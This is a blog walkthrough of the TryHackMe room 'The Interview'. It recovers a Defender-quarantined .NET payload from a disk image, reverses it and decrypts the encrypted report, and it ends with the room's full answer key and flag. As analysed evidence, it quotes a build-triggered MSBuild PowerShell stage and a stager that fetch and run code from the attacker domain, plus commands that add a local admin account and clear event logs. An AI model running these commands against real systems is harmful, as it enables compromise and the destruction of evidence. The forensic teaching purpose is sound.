---
title: "TryHackMe The Interview: Recover a Quarantined Payload and Reverse It"
date: 2026-12-31T17:33:00+05:30
lastmod: 2026-12-31T17:33:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-interview/00-thumbnail.png

categories:
  - TryHackMe
tags:
  - tryhackme
  - thm
  - rooms
  - DFIR
  - digital forensics
  - malware analysis
  - Windows
  - Windows Defender
  - quarantine
  - dnSpy
  - FTK Imager
  - reverse engineering
  - AES
  - .NET

draft: false
description: "The Interview TryHackMe: mount a Windows disk image, recover the quarantined .NET payload from Defender, reverse it in dnSpy, and decrypt the stolen report."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|
|The Interview |![The Interview room icon](https://cdn-images.tryhackme.com/room-icons/69d514a8a643762d5700ec6f-1795102077894)|

The Interview is a hard Windows DFIR room, and it is a full incident packed into one disk image. A security researcher named Randall Pike opened a "technical assessment" from a recruiter, Microsoft Defender raised an alert, and you are handed the forensic image of his machine to reconstruct what ran, what it did, and what it stole. The twist that makes this room worth writing up is the middle of the chain: the payload is gone from disk, Defender quarantined it, and you have to recover the binary from the quarantine store before you can reverse it. If you like disk-level work, the [NTFS Analysis walkthrough](/post/thm-room-ntfsanalysis/) and the [File Carving walkthrough](/post/thm-room-filecarving/) pair well with this one.

The lab gives you an analyst workstation with the evidence at `Desktop\the-interview\capture.E01` and three tools in `Desktop\tools`: FTK Imager, dnSpy, and CyberChef. There are two tasks. Task 1 is the scenario and completes on its own. Task 2 is seven questions, and they walk the timeline from the first email to the final flag.

## Task 1: The scenario

Nothing to submit here. The brief sets the scene: a promising interview that ended with a Defender alert, a preserved disk image, and the question of what Randall missed. Start the lab machine, open the image, and the investigation begins.

## Mounting the evidence

Launch FTK Imager from `Desktop\tools\ftk`, then `File > Image Mounting`, point it at `capture.E01`, and mount it `Physical & Logical` as `Block Device / Read Only`. The image maps as drive `D:`, so the whole filesystem is now browsable and, more usefully, scriptable from PowerShell.

![FTK Imager mounting capture.E01 as drive D](/img/thm-interview/01-ftk-mount.png)

A quick sweep of the user profiles shows the victim account is `rpike`, and the interesting material is on his desktop under `development\TechnicalAssessment`, plus an encrypted file in his Documents. From here I worked almost entirely from an Administrator PowerShell against the mounted `D:` drive.

## Task 2: The delivery (questions 1 to 3)

The "technical assessment" arrived by email. The sender was **ecarter@brightlinesec-careers.thm**, a recruiter persona on the same `brightlinesec-careers.thm` domain that, as we will see, also hosts the payload. That is the answer to the first question and the first red flag: the recruiter and the malware share infrastructure.

The assessment itself is a normal looking Visual Studio project, `TechnicalAssessment`. Its `ReportParser.cs` is a decoy: a tidy "Employee Management Portal" with a SQL injection exercise and a trap flag, `THM{YOU_THOUGHT_IT_WILL_BE_TH1S_EASY??}`, which the answer mask rules out. The real damage lives in the build file. The file that contains the command responsible for initiating the compromise is **TechnicalAssessment.csproj**, which carries a malicious MSBuild target:

```xml
<Target Name="GetFrameworkPaths" BeforeTargets="Build">
  <Exec Command="powershell -enc JABkAGkAcgAg..." />
</Target>
```

Just opening and building the project in Visual Studio runs that `Exec`. Decoding the `-enc` (base64 of UTF-16) blob shows the first stage:

```powershell
  # decoded from the csproj -enc command
  $dir = $env:TEMP
  $file = Join-Path $dir "stager.js"
  Invoke-WebRequest -Uri "http://brightlinesec-careers.thm/stager.js" -OutFile $file
  cscript //nologo $file
```

The JScript stager (still in `%TEMP%`) is the thing that pulls the executable:

```javascript
  var binPath = sysCache + "\\Ms1.exe";
  var fetchCmd = "powershell -NoProfile -ExecutionPolicy Bypass -Command \"Invoke-WebRequest -Uri 'http://brightlinesec-careers.thm/Ms1.exe' -OutFile '" + binPath + "'\"";
  wsh.Run(fetchCmd, 0, true);
  wsh.Run(binPath, 0, false);
```

So the full URL used to download the executable payload is **http://brightlinesec-careers.thm/Ms1.exe**, dropped to `%TEMP%\Ms1.exe` and executed. That answers questions two and three, and it tells us exactly where the payload should be.

## Recovering the payload from Defender quarantine (question 4)

Except it is not there. `%TEMP%\Ms1.exe` is gone, and a recursive search of `rpike` turns up nothing. That is the Defender alert doing its job: the payload was quarantined. The quarantine store on the mounted image confirms it:

```powershell
  gci 'D:\ProgramData\Microsoft\Windows Defender\Quarantine' -Recurse -Force
  #   ...\Quarantine\ResourceData\B3\B3675C91E835022192918EAF71C7F2BFE6232937
```

Defender does not delete quarantined files, it encrypts them in place with a hardcoded RC4 key baked into `mpengine.dll`. For a `ResourceData` entry that key is applied as one clean stream over the whole file, so recovery is: RC4 decrypt the blob, then carve the original `MZ` executable out of it. I rebuilt RC4 in PowerShell with the public static key, decrypted the resource, found the `MZ` header at offset 192, and carved out a 7680 byte PE.

![RC4 decrypting the Defender quarantine resource and carving the MZ payload](/img/thm-interview/02-quarantine-recover.png)

Two details worth stealing for real engagements. First, the live analyst box is also running Defender, so the moment you write the recovered `C:\Ms1.bin` to disk it gets eaten again ("the file contains a virus or potentially unwanted software"). Hash it in memory, or drop it into a folder you have added to `Add-MpPreference -ExclusionPath`. Second, validate the carve: the SHA-256 of my recovered bytes came out to `7d2a9987b74bfcd69bf27db91462f3e90ad7fdb281a7ac71eb1554b373d39df0`, which is both the answer to question four (the SHA-256 of the payload) and proof that I carved the exact original file, not a corrupted fragment.

## Reversing Ms1.exe (questions 5 and 6)

The recovered `Ms1.exe` is a .NET assembly obfuscated with ConfuserEx (`ConfusedBy "Confuser.Core 1.6.0"`, plus `SuppressIldasm`). The obfuscation here is mostly symbol renaming with Unicode control characters, so dnSpy still decompiles clean, readable logic. The `Main` method does three things.

It adds a local account and puts it in the Administrators group through `cmd.exe`:

![dnSpy showing the payload add a local account to Administrators](/img/thm-interview/03-dnspy-account.png)

```csharp
  Arguments = "/c net user support_tech Str0ngAnDS3cureP4ssw0rd /add && net localgroup administrators support_tech /add"
```

So the local account the payload attempts to add to the Administrators group is **support_tech**. It also clears the Windows event logs (`wevtutil cl Setup && wevtutil cl System && wevtutil cl Security && wevtutil cl Application`) to cover its tracks, which is a nice touch for a "what did I overlook" scenario: the logs that would normally answer that are deliberately wiped.

The third action is the interesting one. The payload walks the victim's Documents folder and encrypts the first file it finds that does not already end in `.enc`, writing `file.enc` and deleting the original. The encryptor is a textbook AES routine:

```csharp
  private static byte[] Encrypt(byte[] data, byte[] key, byte[] iv)
  {
      using (Aes aes = Aes.Create())
      {
          aes.KeySize = 256;
          aes.Key = key;
          aes.IV = iv;
          ICryptoTransform t = aes.CreateEncryptor(aes.Key, aes.IV);
          // ... standard CryptoStream write, returns the ciphertext
      }
  }
```

AES-256 in CBC mode with PKCS7 padding (the `Aes.Create()` defaults), and both the key and IV are passed in. Where do they come from? The static constructor, in plaintext:

![dnSpy showing the AES key and IV built from plaintext strings in the static constructor](/img/thm-interview/04-dnspy-key.png)

```csharp
  key = Encoding.UTF8.GetBytes("1NT3RV13W_W3NT_R0GU3_3SC4P3D_133");
  iv  = Encoding.UTF8.GetBytes("B3Y73_T0D3C_1V22");
```

The key string is exactly 32 bytes (a perfect AES-256 key) and the IV string is exactly 16. The encryption key used to protect the report is therefore **1NT3RV13W_W3NT_R0GU3_3SC4P3D_133**, and that is the answer to question six. Note the case: it is `1NT3RV13W` with an uppercase `V`. I lost a few minutes to decrypting with a lowercase `v` I had misread off a strings dump, which turns the key into garbage. When in doubt, pull the literal straight out of the binary bytes rather than retyping it.

{{< ad >}}

## Decrypting the report (question 7)

The file the payload encrypted is `BrightlineSecPartners-InternalReportQ4.csv.enc` in Randall's Documents. With the exact scheme from dnSpy, decryption is one PowerShell block:

```powershell
  $enc = [IO.File]::ReadAllBytes('D:\Users\rpike\Documents\BrightlineSecPartners-InternalReportQ4.csv.enc')
  $a = [Security.Cryptography.Aes]::Create()
  $a.Key = [Text.Encoding]::UTF8.GetBytes('1NT3RV13W_W3NT_R0GU3_3SC4P3D_133')
  $a.IV  = [Text.Encoding]::UTF8.GetBytes('B3Y73_T0D3C_1V22')
  $dec = $a.CreateDecryptor().TransformFinalBlock($enc, 0, $enc.Length)
  [Text.Encoding]::UTF8.GetString($dec)
```

That returns a clean CSV of "internal" vulnerability reports. The last row has a suspiciously long hex value in its `Access_Token` column, starting `54484d7b`, which is `THM{` in ASCII. Hex-decoding that field gives the flag:

![PowerShell decrypting the report and hex-decoding the flag](/img/thm-interview/05-decrypt-flag.png)

The flag is **THM{H3y_S0_1s_iT_S4f3_T0_SaY_Th3_InterVi3w_W3nT_W3ll?!}**, which reads as "hey, so is it safe to say the interview went well?!" and matches the answer mask down to the trailing `?!`. Submitting it completes the room.

![The Interview room completed at 100 percent](/img/thm-interview/06-room-complete.png)

## Room summary

| Question | Answer |
|---|---|
| Email that sent the assessment | ecarter@brightlinesec-careers.thm |
| File with the compromise command | TechnicalAssessment.csproj |
| Payload download URL | http://brightlinesec-careers.thm/Ms1.exe |
| Payload SHA-256 | 7d2a9987b74bfcd69bf27db91462f3e90ad7fdb281a7ac71eb1554b373d39df0 |
| Account added to Administrators | support_tech |
| Report encryption key | 1NT3RV13W_W3NT_R0GU3_3SC4P3D_133 |
| Flag | THM{H3y_S0_1s_iT_S4f3_T0_SaY_Th3_InterVi3w_W3nT_W3ll?!} |

## Wrap-up

Two takeaways from this one.

First, quarantine is not deletion. Windows Defender stores quarantined samples RC4-encrypted with a static key from `mpengine.dll`, so a deleted payload is still recoverable offline directly from the disk image. Carve the `MZ` out of the decrypted `ResourceData` stream and validate it against a known hash before you trust it. The anti-forensics in this sample (self-delete plus `wevtutil cl` log wiping) is exactly the scenario where the quarantine store is the last copy of the evidence, so it is worth knowing how to crack it open.

Second, hardcoded crypto is only ever as strong as its key handling. This payload used real AES-256-CBC, but the key and IV were plaintext UTF-8 strings sitting in the static constructor. Once you recover the binary, the "protected" report decrypts in a few lines, and the whole encrypt-and-exfiltrate stage collapses. Reversing beats guessing: the clean byte-length fit (32 and 16) hinted at raw key and IV, but only the decompiled `.cctor` told me the exact strings and their case, which is what made the decryption work on the first honest attempt.

Room solved 100%: 2 tasks, 7 answers.
